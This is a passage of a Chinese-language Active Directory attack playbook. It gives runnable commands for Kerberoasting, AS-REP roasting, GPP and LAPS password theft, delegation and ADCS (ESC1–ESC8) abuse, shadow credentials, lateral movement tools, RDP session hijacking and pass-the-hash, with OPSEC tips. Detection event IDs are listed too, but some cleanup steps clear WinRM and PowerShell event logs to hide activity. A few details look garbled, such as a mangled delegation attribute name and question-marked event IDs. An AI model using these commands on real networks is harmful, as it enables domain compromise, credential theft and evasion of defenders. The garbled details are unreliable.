**检测**：4688 `ntdsutil`/`diskshadow`/`vssadmin`（含 `create full`、`add volume`）、VSS 服务 7036 启动、Sysmon 11 对 `ntds.dit` 副本的创建；ESENT 事件 216/325（数据库被复制/快照挂载）；4663（SACL 下对 `C:\Windows\NTDS\ntds.dit` 的读）。
**清理**：
```powershell
vssadmin delete shadows /for=C: /quiet
Remove-Item C:\Windows\Temp\ntds -Recurse -Force
Remove-Item C:\Windows\Temp\ntds.dit,C:\Windows\Temp\SYSTEM,C:\Windows\Temp\ds.txt -Force
```

### 2.3 Kerberoast（SPN 账户离线爆破）

```bash
# 枚举 + 直接请求 TGS（-request 才会拿票据）
GetUserSPNs.py [DOM]/user:'pass' -dc-ip [DC] -request -outputfile kerberoast.txt
GetUserSPNs.py [DOM]/user:'pass' -dc-ip [DC] -request -outputfile kerb.txt -request-user svc_sql
GetUserSPNs.py -hashes :[NTLM] [DOM]/user -dc-ip [DC] -request
GetUserSPNs.py -k -no-pass [DOM]/user -dc-ip [DC] -request   # 票据登录

# 输出处理成 hashcat 格式后爆破
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
john --format=krb5tgs --wordlist=rockyou.txt kerb.txt
```

```powershell
# [目标] Rubeus 版（可控 opsec：/rc4opsec 只请求 RC4 且跳过已支持 AES 的账户）
Rubeus.exe kerberoast /outfile:kerb.txt /rc4opsec /nowrap
Rubeus.exe kerberoast /user:svc_sql /outfile:one.txt /nowrap
Rubeus.exe kerberoast /domain:[DOM] /dc:[DC] /creduser:[DOM]\user /credpassword:pass /outfile:all.txt
```

**前置**：任意域用户即可（默认 Domain Users 有读 SPN 的权限）；目标账户需有 SPN 且开启了可爆破的加密类型。
**读回**：`$krb5tgs$23$*svc_sql$DOM.LOCAL$MSSQLSvc/db01.dom.local:1433*$...` — `$23$` = RC4（13100），`$18$` = AES256（19700，慢得多）；`ServicePrincipalName` 表明该账户跑什么服务（MSSQL/HTTP/CIFS），爆破成功后直接登录对应服务。
**检测**：**4769** `Ticket Encryption Type: 0x17`（RC4）+ 同一账户短时间大量 TGS 请求 + 请求源非该服务主机；4769 失败码 `0x1b`/`0x6` 密集出现是喷洒特征；若域内正常只用 AES，任何 0x17 都是强信号。
**清理**：Kerberoast 不改 AD；只删攻击机上的 hash 文件。已爆破的账户若被改密或加 SPN，需还原（`setspn -D`）。

### 2.4 AS-REP Roasting（关闭预认证的账户）

```bash
# 无需任何凭据，只要有用户名列表
GetNPUsers.py [DOM]/ -usersfile users.txt -no-pass -dc-ip [DC] -format hashcat -outputfile asrep.txt
GetNPUsers.py [DOM]/svc_legacy -no-pass -dc-ip [DC] -format hashcat
GetNPUsers.py [DOM]/user:'pass' -dc-ip [DC] -request -outputfile asrep.txt   # 带凭据枚举 DONT_REQ_PREAUTH

hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
john --format=krb5asrep --wordlist=rockyou.txt asrep.txt
```

```powershell
Rubeus.exe asreproast /outfile:asrep.txt /format:hashcat
Rubeus.exe asreproast /user:svc_legacy /dc:[DC] /format:hashcat
# 枚举可 AS-REP 的账户（需要 LDAP 读权限）
Get-ADUser -Filter * -Properties DoesNotRequirePreAuth | Where-Object {$_.DoesNotRequirePreAuth} | Select SamAccountName
```

**前置**：账户 `userAccountControl` 含 `DONT_REQ_PREAUTH (0x400000)`；用户名可枚举（LDAP 匿名/已认证、或 `kerbrute userenum`）。
**读回**：`$krb5asrep$23$svc_legacy@DOM.LOCAL:...` — 直接是 AS-REP 加密段，`-m 18200`；爆破成功 = 该账户明文口令。
**检测**：**4768** 且 `Pre-Authentication Type: 0`（无预认证）+ 加密类型 0x17；同一源 IP 对大量用户发 4768 是喷洒/枚举特征；Kerberos 错误 `KRB5KDC_ERR_PREAUTH_REQUIRED` 大量出现属于枚举噪音。
**清理**：无 AD 改动。

### 2.5 GPP 密码（cpassword）

```bash
# 从 SYSVOL 里搜 Groups.xml / Services.xml / ScheduledTasks.xml
Get-GPPPassword.py -no-pass [DOM]/user:'pass'@[DC]
Get-GPPPassword.py [DOM]/user:'pass'@[DC] -dc-ip [DC]
Get-GPPPassword.py -xmlfile Groups.xml       # 离线解本地文件

# 手工 cpassword 解密（AES key 微软公开）
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

```powershell
# [目标] 直接在一台域内主机上抓
findstr /S /I cpassword \\[DOM]\SYSVOL\[DOM]\Policies\*.xml
Get-ChildItem -Path "\\[DOM]\SYSVOL\[DOM]\Policies" -Recurse -Include *.xml |
  Select-String -Pattern "cpassword" -List
```

**前置**：任意域用户（SYSVOL 默认对所有认证用户可读）；MS14-025 之后新策略不再写 cpassword，但老环境存量极多。
**读回**：`cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw"` + `userName="DOM\LocalAdmin"` + `newName=` → 解出 `Local*P4ssw0rd`，多用于**批量本地管理员**账户 → 直接横向。
**检测**：**5145**（Detailed File Share，相对目标 `\Policies\{GUID}\Machine\Preferences\Groups\Groups.xml`）+ 4661（对象句柄）；SYSVOL 递归遍历表现为短时间大量 5145。
**清理**：不动 SYSVOL。若已用该密码横向，评估是否要在目标上清理登录痕迹。

### 2.6 LAPS 密码读取

```powershell
# [目标] 传统 LAPS 模块
Import-Module AdmPwd.PS
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime |
  Select Name,ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime
Get-LAPSPassword -ComputerName SRV01.[DOM]

# Windows LAPS（2023+ 内置）
Get-LapsADPassword -Identity SRV01 -AsPlainText
Get-LapsADPassword -Identity SRV01 -AsPlainText -Domain [DOM] -Credential (Get-Credential)
```

```bash
# Linux 侧：LDAP 直读属性
ldapsearch -x -H ldap://[DC] -D 'user@[DOM]' -w 'pass' \
  -b 'dc=dom,dc=local' "(ms-Mcs-AdmPwd=*)" cn ms-Mcs-AdmPwd ms-Mcs-AdmPwdExpirationTime
# Windows LAPS 属性名是 msLAPS-Password（JSON，含明文口令）
ldapsearch -x -H ldap://[DC] -D 'user@[DOM]' -w 'pass' -b 'dc=dom,dc=local' "(msLAPS-Password=*)" cn msLAPS-Password
```

**前置**：对目标计算机对象有 `ms-Mcs-AdmPwd` 属性的 **Read** 权限（ACL 里的 extended right `ba33815a-4f93-4c76-87f3-57574bff8109`），或 `All Extended Rights`；Windows LAPS 对应读 `msLAPS-Password`。默认只有 Domain Admins / 被委派组有。
**读回**：31 字符随机串（传统 LAPS）；`msLAPS-Password` 是 JSON：`{"n":"Administrator","t":"...","p":"Str0ngP@ss"}`，`t` 是下次轮换时间 —— 在 `t` 之前该密码一直有效。
**检测**：**4662**（对该计算机对象的 Control Access Right 读取，属性 GUID `ba33815a-...`）+ 大批量 4662 表示全量枚举（BloodHound/LAPSToolkit 特征）；LDAP 查询 `(ms-Mcs-AdmPwd=*)` 在 1644 昂贵查询日志里可见。
**清理**：不改 AD；用完的 LAPS 密码在轮换前仍有效，攻击机侧删除导出文件。

### 2.7 委派滥用

```bash
# ── 非约束委派：先看谁 TRUSTED_FOR_DELEGATION ──
ldapsearch -x -H ldap://[DC] -D 'user@[DOM]' -w 'pass' -b 'dc=dom,dc=local' \
  "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" cn dNSHostName

# 1) 强制 DC 向受控主机认证（printerbug / PetitPotam）
printerbug.py [DOM]/user:'pass'@[DC] 10.10.10.50
python3 PetitPotam.py -u user -p pass -d [DOM] 10.10.10.50 [DC]

# 2) 在受控主机上收 TGT（Rubeus monitor / krbrelayx）
Rubeus.exe monitor /interval:5 /nowrap /filteruser:[DC]$
# 3) 拿到的 base64 票据直接注入
Rubeus.exe ptt /ticket:<base64>
# 4) 或用 getST 走 S4U（拿到可转发的 TGS）
getST.py -dc-ip [DC] -spn 'cifs/[DC].[DOM]' -impersonate administrator '[DOM]/user:pass'
export KRB5CCNAME=administrator.ccache && secretsdump.py -k -no-pass [DC]

# ── 约束委派：S4U2Self + S4U2Proxy ──
getST.py -dc-ip [DC] -spn 'cifs/[TGT].[DOM]' -impersonate administrator '[DOM]/svc_deleg:pass'
getST.py -dc-ip [DC] -spn 'cifs/[TGT]' -impersonate administrator -altservice 'http/[TGT]' '[DOM]/svc_deleg:pass'
getST.py -dc-ip [DC] -spn 'cifs/[TGT]' -impersonate administrator -hashes :[NTLM] '[DOM]/svc_deleg'

# ── 基于资源的约束委派 RBCD ──
# 1) 拿一台机器的控制权（新建机器账户，默认 MachineAccountQuota=10）
addcomputer.py -computer-name 'FAKE01$' -computer-pass 'P@ssw0rd!23' -dc-ip [DC] '[DOM]/user:pass'
# 2) 把 FAKE01$ 写到目标的 msDS-AllowedToActivate 上
rbcd.py -delegate-from 'FAKE01$' -delegate-to 'SRV01$' -action write -dc-ip [DC] '[DOM]/user:pass'
rbcd.py -delegate-from 'FAKE01$' -delegate-to 'SRV01$' -action read -dc-ip [DC] '[DOM]/user:pass'
# 3) S4U 拿目标机器上的 administrator
getST.py -dc-ip [DC] -spn 'cifs/SRV01.[DOM]' -impersonate administrator '[DOM]/FAKE01$:P@ssw0rd!23'
export KRB5CCNAME=administrator.ccache && secretsdump.py -k -no-pass SRV01.[DOM]
# 4) 清理
rbcd.py -delegate-from 'FAKE01$' -delegate-to 'SRV01$' -action clear -dc-ip [DC] '[DOM]/user:pass'
```

**前置**：
- 非约束委派：目标主机 `TRUSTED_FOR_DELEGATION` 且能强制 DC 认证（PrintNightmare 修补后 printerbug 仍常可用；不行换 PetitPotam / DFSCoerce / ShadowCoerce）。
- 约束委派：控制 `msDS-AllowedToDelegateTo` 里列出的服务账户（有明文/hash）+ 该账户对目标 SPN 有 `AllowedToAct`。
- RBCD：对目标计算机对象有 `GenericWrite`/`WriteProperty`（`msDS-AllowedToActivate`），且 `MachineAccountQuota > 0` 或已有可控机器账户。
**读回**：`getST` 输出 `Saving ticket in administrator.ccache` + `[-] Could not decrypt TGT` 表示票据拿到但需 `-hashes`/`-aesKey` 才能用；`rbcd read` 显示 `msDS-AllowedToActivate: FAKE01$` 说明写入成功。
**检测**：**5136**（目录对象修改，属性 `msDS-AllowedToActivate`/`msDS-AllowedToDelegateTo`，Subject 为非管理员）；**4741**（计算机账户创建，`FAKE01$`）；**4769** 带 S4U2Self/S4U2Proxy 语义（`Transited Services` 字段非空、Ticket Options `0x40810000`）；强制认证会在 DC 上留 4624 type 3 到攻击机 + `Spooler` 服务 7036/8088? —— 以 4624 + 445/135 连接为主。
**清理**：
```powershell
# 删除伪造机器账户
Remove-ADComputer -Identity 'FAKE01$' -Confirm:$false
# 还原委派属性（用 rbcd clear / 手工 Set-ADComputer）
Set-ADComputer SRV01 -Clear 'msDS-AllowedToActivate'
```

### 2.8 ADCS：`Certipy find` + ESC1–ESC8

```bash
# ── 枚举（一次拿全，含所有 ESC 标记）──
certipy find -u user@[DOM] -p 'pass' -dc-ip [DC] -vulnerable -stdout
certipy find -u user@[DOM] -p 'pass' -dc-ip [DC] -old -vulnerable -stdout -json out.json
```

```bash
# ── ESC1：模板允许 enrollee supplies SAN + 客户端认证 EKU ──
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] \
  -template 'VulnTemplate' -upn 'administrator@[DOM]'
certipy auth -pfx administrator.pfx -dc-ip [DC]
# 拿到的 NTLM 直接 DCSync
secretsdump.py -hashes :<NTLM> '[DOM]/administrator'@[DC] -just-dc-ntlm
```

```bash
# ── ESC2：Any Purpose / 无 EKU 模板 ──
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] \
  -template 'AnyPurpose' -upn 'administrator@[DOM]'
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

```bash
# ── ESC3：注册代理（Enrollment Agent）──
# 1) 申请代理证书
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] \
  -template 'EnrollmentAgent'
# 2) 以代理身份代管理员申请
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] \
  -template 'User' -on-behalf-of '[DOM]\administrator' -pfx enrollmentagent.pfx
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

```bash
# ── ESC4：对模板有写权限 → 改成 ESC1 ──
certipy template -u user@[DOM] -p 'pass' -template 'VulnTemplate' -save-old -dc-ip [DC]
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] \
  -template 'VulnTemplate' -upn 'administrator@[DOM]'
certipy auth -pfx administrator.pfx -dc-ip [DC]
# 还原模板（必须）
certipy template -u user@[DOM] -p 'pass' -template 'VulnTemplate' -configuration old_template.json -dc-ip [DC]
```

```bash
# ── ESC6：CA 开了 EDITF_ATTRIBUTESUBJECTALTNAME2 ──
# 任意可注册模板 + 请求里塞 SAN
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] \
  -template 'User' -upn 'administrator@[DOM]' -dc-ip [DC]
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

```bash
# ── ESC7：对 CA 有 ManageCA / ManageCertificates ──
# 1) 把自己加成 CA officer
certipy ca -u user@[DOM] -p 'pass' -ca 'CORP-CA' -add-officer user -dc-ip [DC]
# 2) 启用 SubCA 模板（可自定义 SAN）
certipy ca -u user@[DOM] -p 'pass' -ca 'CORP-CA' -enable-template 'SubCA' -dc-ip [DC]
# 3) 请求（会 pending）
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] \
  -template 'SubCA' -upn 'administrator@[DOM]'
# 4) 以 officer 身份批准 + 取回
certipy ca -u user@[DOM] -p 'pass' -ca 'CORP-CA' -issue-request <RequestID> -dc-ip [DC]
certipy req -u user@[DOM] -p 'pass' -ca 'CORP-CA' -target ca.[DOM] -retrieve <RequestID>
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

```bash
# ── ESC8：HTTP 端点 NTLM 中继（certsrv 无 EPA）──
# 1) 起中继（certipy 一体化，最省事）
certipy relay -target http://ca.[DOM] -template 'DomainController' -ca 'CORP-CA'
# 2) 或 ntlmrelayx
impacket-ntlmrelayx -t http://ca.[DOM]/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController
# 3) 强制 DC 认证过来
printerbug.py [DOM]/user:'pass'@[DC] 10.10.10.50
python3 PetitPotam.py 10.10.10.50 [DC]
# 4) 用拿到的 DC 机器证书 DCSync
certipy auth -pfx dc01.pfx -dc-ip [DC]
secretsdump.py -hashes :<DC机器账户NTLM> '[DOM]/DC01$'@[DC] -just-dc-ntlm
```

**前置一览**：
| ESC | 需要的权限 |
|---|---|
| ESC1 | 对模板有 Enroll + 模板 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` + Client Auth EKU |
| ESC2 | 对 Any Purpose/无 EKU 模板有 Enroll |
| ESC3 | 对 Enrollment Agent 模板有 Enroll + 目标模板允许 `on-behalf-of` |
| ESC4 | 模板对象 `GenericWrite`/`WriteDacl`/`WriteProperty` |
| ESC6 | 任意可注册模板 + CA 标志 `EDITF_ATTRIBUTESUBJECTALTNAME2` |
| ESC7 | CA 对象 `ManageCA` 或 `ManageCertificates` |
| ESC8 | 网络可达 CA 的 HTTP 注册端点（80/443）+ 能强制某高权账户认证 |
**读回**：`certipy find` 的 JSON 里 `"Enabled": true` + `"[!] Vulnerabilities": {"ESC1": "..."}` 是判定依据；`certipy req` 成功输出 `Got certificate!` + `Saved certificate and private key to 'administrator.pfx'`；`certipy auth` 输出 `Got hash for 'administrator@dom.local': 5fbc3d5f...`（PKINIT 拿 NTLM）。
**检测**：**4886**（证书服务收到请求）、**4887**（证书颁发）、**4899/4900**（模板/CA 配置变更，ESC4/ESC7 必留）、**4768** 带 PKINIT（`Pre-Auth` + `Certificate` 字段）+ 4800? 不适用 —— 以 4886/4887 + `Certificate Services` 日志为主；ESC8 在 CA 上表现为 4624 type 3 来自非预期主机 + IIS 日志 `POST /certsrv/certfnsh.asp`。
**清理**：
```powershell
# 删除已颁发证书（吊销）
certutil -CRL
certutil -revoke <SerialNumber>
# 还原模板/CA 配置
certipy template -u user@[DOM] -p 'pass' -template 'VulnTemplate' -configuration old_template.json -dc-ip [DC]
certipy ca -u user@[DOM] -p 'pass' -ca 'CORP-CA' -remove-officer user -dc-ip [DC]
```

### 2.9 Shadow Credentials（`msDS-KeyCredentialLink`）

```bash
# 一键：加 key credential → 用 PKINIT 认证 → 自动解出 hash
certipy shadow auto -u user@[DOM] -p 'pass' -account 'svc_sql' -dc-ip [DC]
certipy shadow auto -u user@[DOM] -p 'pass' -account 'SRV01$' -dc-ip [DC]

# 分步
certipy shadow add -u user@[DOM] -p 'pass' -account 'svc_sql' -dc-ip [DC]
certipy shadow list -u user@[DOM] -p 'pass' -account 'svc_sql' -dc-ip [DC]
certipy auth -pfx svc_sql.pfx -dc-ip [DC]
certipy shadow remove -u user@[DOM] -p 'pass' -account 'svc_sql' -device-id <DeviceID> -dc-ip [DC]
```

```powershell
# [目标] Whisker 等价（免 Python 环境）
Whisker.exe add /target:svc_sql /domain:[DOM] /dc:[DC] /path:C:\Windows\Temp\cert.pfx /password:Passw0rd
Whisker.exe list /target:svc_sql /domain:[DOM] /dc:[DC]
Whisker.exe clear /target:svc_sql /domain:[DOM] /dc:[DC] /device:id
```

**前置**：对目标对象有 `GenericWrite` / `WriteProperty`（属性 `msDS-KeyCredentialLink`）或 `AddKeyCredentialLink` 扩展权限；目标账户/机器支持 PKINIT（域内默认支持）。
**读回**：`certipy shadow auto` 输出 `[+] Got hash for 'svc_sql': ...` 即完成；`shadow list` 里的 `DeviceID` 用于精确清理，残留的 KeyCredential 是持久化后门（**必须清**）。
**检测**：**5136**（属性 `msDS-KeyCredentialLink` 修改，Subject 为普通用户是强信号）；**4768** 带 PKINIT 但该账户平时不用证书；`Whisker.exe`/`certipy` 进程与 `cert.pfx` 落地。
**清理**：
```bash
certipy shadow remove -u user@[DOM] -p 'pass' -account 'svc_sql' -device-id <DeviceID> -dc-ip [DC]
```
```powershell
Whisker.exe clear /target:svc_sql /domain:[DOM] /dc:[DC]
Remove-Item C:\Windows\Temp\cert.pfx -Force
```

---

## 三、横向执行

### 3.1 `psexec.py`（服务创建，最稳最响）

```bash
psexec.py [DOM]/user:'pass'@[TGT]
psexec.py -hashes :[NTLM] [DOM]/user@[TGT]
psexec.py -hashes :[NTLM] [DOM]/user@[TGT] cmd.exe /c "whoami && ipconfig"
psexec.py -k -no-pass [DOM]/user@[TGT].[DOM]                  # Kerberos
psexec.py -service-name WinUpdSvc -codec utf-8 -shell-type powershell [DOM]/user:'pass'@[TGT]
psexec.py -target-ip 10.10.10.20 -port 445 [DOM]/user:'pass'@SRV01   # 只给主机名时指定 IP
```

**前置**：目标本地管理员（本地 Administrators 或 Domain Admins）；445 + ADMIN$ 可写；SMB 签名不强制（或已用 Kerberos）。
**读回**：`[*] Requesting shares on [TGT]...` → `[*] Found writable share ADMIN$` → `[*] Uploading file ...` → `[*] Starting service ...` → `nt authority\system` 提示符。失败点判读：`STATUS_ACCESS_DENIED` = 权限不够；`STATUS_LOGON_FAILURE` = 凭据错；`ERROR_SERVICE_ALREADY_RUNNING` = 残留服务名冲突（换 `-service-name`）。
**检测**：**7045**（System，服务安装，ImagePath 指向 `%TEMP%\*.exe` 或 `PSEXESVC`）、**4697**（Security，需开「审核安全事件」）、Sysmon 13（注册表 `HKLM\SYSTEM\CurrentControlSet\Services\PSEXESVC`）、Sysmon 1（`PSEXESVC.exe` 拉起 `cmd.exe`）；文件 `C:\Windows\PSEXESVC.exe`。
**清理**：
```powershell
sc.exe stop PSEXESVC
sc.exe delete PSEXESVC
Remove-Item C:\Windows\PSEXESVC.exe -Force -ErrorAction SilentlyContinue
```

### 3.2 `wmiexec.py`（WMI 进程创建，无服务落地）

```bash
wmiexec.py [DOM]/user:'pass'@[TGT]
wmiexec.py -hashes :[NTLM] [DOM]/user@[TGT] "whoami /all"
wmiexec.py [DOM]/user:'pass'@[TGT] -shell-type powershell -codec utf-8
wmiexec.py -k -no-pass [DOM]/user@[TGT].[DOM]
wmiexec.py -share C$ -dc-ip [DC] [DOM]/user:'pass'@[TGT] "ipconfig /all"
```

**前置**：目标本地管理员 + 远程 WMI 权限（`Remote Enable` + `Execute Methods`）；135 + 动态 RPC 端口、445（回传输出）。
**读回**：`[*] Launching command shell...` 后直接出结果；输出走 `\\[TGT]\ADMIN$\__<timestamp>` 临时文件，命令结束自动删。无输出但无报错 = 输出文件被 AV 拦截（改 `-share` 或换 smbexec）。
**检测**：**4688** `WmiPrvSE.exe` 为父进程拉起 `cmd.exe`/`powershell.exe`（强信号，正常业务极少）；Sysmon 1 同父子关系；Sysmon 11 在 `C:\Windows\Temp\__*` 或 `ADMIN$\__*`；WMI-Activity 操作日志 5857/5860/5861。
**清理**：
```powershell
Remove-Item C:\Windows\Temp\__* -Force -ErrorAction SilentlyContinue
Get-CimInstance Win32_Process -Filter "Name='WmiPrvSE.exe'" | Stop-Process -Force
```

### 3.3 `smbexec.py`（半交互，服务 + cmd）

```bash
smbexec.py [DOM]/user:'pass'@[TGT]
smbexec.py -hashes :[NTLM] [DOM]/user@[TGT]
smbexec.py -share C$ -service-name FakeSvc -codec utf-8 [DOM]/user:'pass'@[TGT]
smbexec.py -k -no-pass [DOM]/user@[TGT].[DOM]
# 单命令
smbexec.py [DOM]/user:'pass'@[TGT] "net localgroup administrators"
```

**前置**：本地管理员；445 + 可写共享（默认 `C$`）；服务控制管理器可远程创建服务。
**读回**：`[!] Launching semi-interactive shell - Careful what you execute` 后逐条回显；输出经 `%TEMP%\__output` 回传。若返回空且服务 1053 超时 = 目标 SCM 被限制或 AV 拦了 `cmd.exe /Q /c`。
**检测**：**7045**（服务名随机，ImagePath 为 `%COMSPEC%` 或 `cmd.exe /Q /c`）、**4688** `cmd.exe` 由 `services.exe` 拉起、`%TEMP%\execute.bat`/`__output` 文件（Sysmon 11）；服务启动失败会在 System 日志留 7000/7009。
**清理**：
```powershell
Get-Service FakeSvc -ErrorAction SilentlyContinue | ForEach-Object { sc.exe delete $_.Name }
Remove-Item C:\Windows\Temp\execute.bat,C:\Windows\Temp\__output -Force -ErrorAction SilentlyContinue
```

### 3.4 `atexec.py`（计划任务）

```bash
atexec.py [DOM]/user:'pass'@[TGT] "whoami"
atexec.py -hashes :[NTLM] [DOM]/user@[TGT] "powershell -enc <base64>"
atexec.py -k -no-pass [DOM]/user@[TGT].[DOM] "hostname"
atexec.py -session 0 [DOM]/user:'pass'@[TGT] "whoami"     # 指定会话
```

**前置**：本地管理员 + 远程计划任务（`Task Scheduler` 服务）；445 回传结果。
**读回**：命令 stdout 直接打印（结果写入 `C:\Windows\Temp\<随机>.tmp` 再取回）；返回空但无错 = 任务已跑但输出文件被清理/拦截。
**检测**：**4698**（计划任务创建）+ **106**（TaskScheduler/Operational，任务已注册）+ **200/201**（任务动作执行）；Sysmon 11 对 `C:\Windows\Temp\*.tmp`；任务名随机且 Author 为发起账户。
**清理**：
```powershell
schtasks /query /fo LIST /v | findstr /i "TaskName.*[0-9a-f]"
schtasks /delete /tn "<TaskName>" /f
Remove-Item C:\Windows\Temp\*.tmp -Force -ErrorAction SilentlyContinue
```

### 3.5 `evil-winrm`（5985/5986）

```bash
evil-winrm -i [TGT] -u user -p 'pass'
evil-winrm -i [TGT] -u user -H [NTLM]
evil-winrm -i [TGT] -u user -p 'pass' -S -c /path/cert.pem -k /path/key.pem    # 5986
evil-winrm -i [TGT] -u user -p 'pass' -s /opt/ps1 -e /opt/exe                  # 上传/下载目录
evil-winrm -i [TGT] -u user -p 'pass' -P 5986 -S
# 会话内
*Evil-WinRM* PS> upload /opt/tool.exe C:\Windows\Temp\tool.exe
*Evil-WinRM* PS> download C:\Windows\Temp\loot.zip /tmp/loot.zip
*Evil-WinRM* PS> menu
```

**前置**：目标开启 WinRM（`Enable-PSRemoting -Force`）+ 端口 5985/5986；账户在 `Remote Management Users` 或 Administrators；域账户需 Kerberos 或显式 `-u DOM\user`。
**读回**：`Info: Establishing connection to remote endpoint` + PowerShell 提示符即成功；`WinRM::WSMV::CreatePipeline` 错误 = 认证方式不匹配（尝试 `-u 'DOM\user'` 或改 NTLM hash）。
**检测**：**4103**（PowerShell 模块日志）、**4104**（脚本块日志，最有价值 —— 直接看到明文脚本）、**91**（WinRM/Operational，会话创建）、**4624** type 3 + `wsmprovhost.exe`（4688）；网络侧 5985 明文 HTTP + `WSMAN` User-Agent。
**清理**：
```powershell
Remove-Item C:\Windows\Temp\tool.exe -Force
wevtutil cl "Microsoft-Windows-WinRM/Operational"
wevtutil cl "Microsoft-Windows-PowerShell/Operational"
```

### 3.6 RDP 劫持 / 会话影子

```powershell
# [目标，需 SYSTEM] 列会话
query user
qwinsta
# 把别人的会话（ID 3）接到自己的 RDP 会话上（ID 2），不需要对方密码
tscon 3 /dest:rdp-tcp#2
# 断开自己的会话但保留进程（断线后会话仍可用 tscon 接管）
tscon 2 /dest:console

# 开启 RDP（若未开）
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
net localgroup "Remote Desktop Users" user /add
```

```powershell
# RDP 影子（不需要密码，看/控别人桌面；需目标允许 shadow）
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f
# 攻击机发起（/control 可交互，/noConsentPrompt 需策略允许）
mstsc /shadow:3 /v:[TGT] /control
mstsc /shadow:3 /v:[TGT] /noConsentPrompt
```

**前置**：`tscon` 需要 **SYSTEM**（`SeTcbPrivilege`）—— 先 `psexec -s` 或 `GodPotato` 提权；影子会话需要目标策略 `Shadow=2` 且发起者在 `Remote Desktop Users`/管理员。
**读回**：`query user` 的 `>` 标记是当前会话，`Disc` 状态表示已断线但仍在运行（**断线会话是劫持首选**）；`tscon` 无输出即成功，之后重新 `mstsc /v:[TGT]` 直接落进目标会话。
**检测**：**4778/4779**（会话重连/断开）、**4624** type 10（RemoteInteractive）/ type 7（Unlock）、**1149**（TerminalServices-RemoteConnectionManager，用户认证成功）、**9009**（Desktop Window Manager 影子相关）；`tscon.exe` 由非 `svchost` 父进程拉起是强信号。
**清理**：
```powershell
# 恢复 RDP 策略（如果改过）
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 1 /f
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /f
logoff 3   # 结束被劫持的会话（会踢掉真实用户，谨慎）
```

### 3.7 DCOM

```bash
# MMC20.Application：最通用
dcomexec.py -object MMC20 [DOM]/user:'pass'@[TGT]
dcomexec.py -object MMC20 -hashes :[NTLM] [DOM]/user@[TGT] "cmd /c whoami"

# ShellWindows / ShellBrowserWindow（需交互式桌面会话，成功率看环境）
dcomexec.py -object ShellWindows [DOM]/user:'pass'@[TGT]
dcomexec.py -object ShellBrowserWindow -hashes :[NTLM] [DOM]/user@[TGT]

# Kerberos
dcomexec.py -object MMC20 -k -no-pass [DOM]/user@[TGT].[DOM] "hostname"
```

**前置**：目标本地管理员（DCOM 激活需要 `Remote Activation` + 管理员）；135 + 动态 RPC；`MMC20` 走 `mmc.exe`，无交互桌面也能跑。
**读回**：`[!] Launching semi-interactive shell - Careful what you execute` + 命令输出；`DCOM call was rejected` = 激活权限不足或 RPC 端口被防火墙拦（需 49152-65535 段）。
**检测**：**4688** `mmc.exe`/`dllhost.exe` 由 `svchost.exe (DcomLaunch)` 拉起并生成子进程 `cmd.exe`（父子链异常）；Sysmon 3（网络连接 `mmc.exe` → 攻击机 445）；RPC 端点映射 135 的 `EPM` 查询。
**清理**：无持久化；结束残留进程：
```powershell
Get-Process mmc,dllhost -ErrorAction SilentlyContinue | Where-Object {$_.StartTime -gt (Get-Date).AddMinutes(-10)} | Stop-Process -Force
```

### 3.8 哈希传递 / Overpass-the-Hash

```bash
# ── PtH：直接用 NTLM 认证 ──
nxc smb [TGT] -u user -H [NTLM]
nxc winrm [TGT] -u user -H [NTLM]
secretsdump.py -hashes :[NTLM] [DOM]/user@[TGT]
psexec.py -hashes :[NTLM] [DOM]/user@[TGT]
xfreerdp /v:[TGT] /u:user /d:[DOM] /pth:[NTLM] /cert:ignore    # 需目标开 Restricted Admin
wmiexec.py -hashes :[NTLM] [DOM]/user@[TGT]

# ── Overpass-the-Hash：NTLM → Kerberos TGT ──
Rubeus.exe asktgt /user:svc_sql /rc4:[NTLM] /domain:[DOM] /dc:[DC] /ptt /opsec /nowrap
Rubeus.exe asktgt /user:svc_sql /aes256:<AES256> /domain:[DOM] /dc:[DC] /ptt /opsec
Rubeus.exe asktgt /user:svc_sql /certificate:cert.pfx /password:Passw0rd /ptt /opsec
# mimikatz 等价（起一个新进程带 LSA 凭据）
mimikatz # sekurlsa::pth /user:svc_sql /domain:[DOM] /ntlm:[NTLM] /run:cmd.exe
mimikatz # sekurlsa::pth /user:svc_sql /domain:[DOM] /aes256:<AES256> /run:powershell.exe
```

**前置**：目标账户的 NTLM/AES key（来自 lsass dump / NTDS / DCSync）；PtH 到 SMB/WMI 需目标本地管理员；OPSEC 版 `asktgt` 会把 RC4 请求伪装成正常预认证流程（`/opsec` 用 AS-REQ 而非 TGS-REQ，并省略 `sname` 噪音参数）。
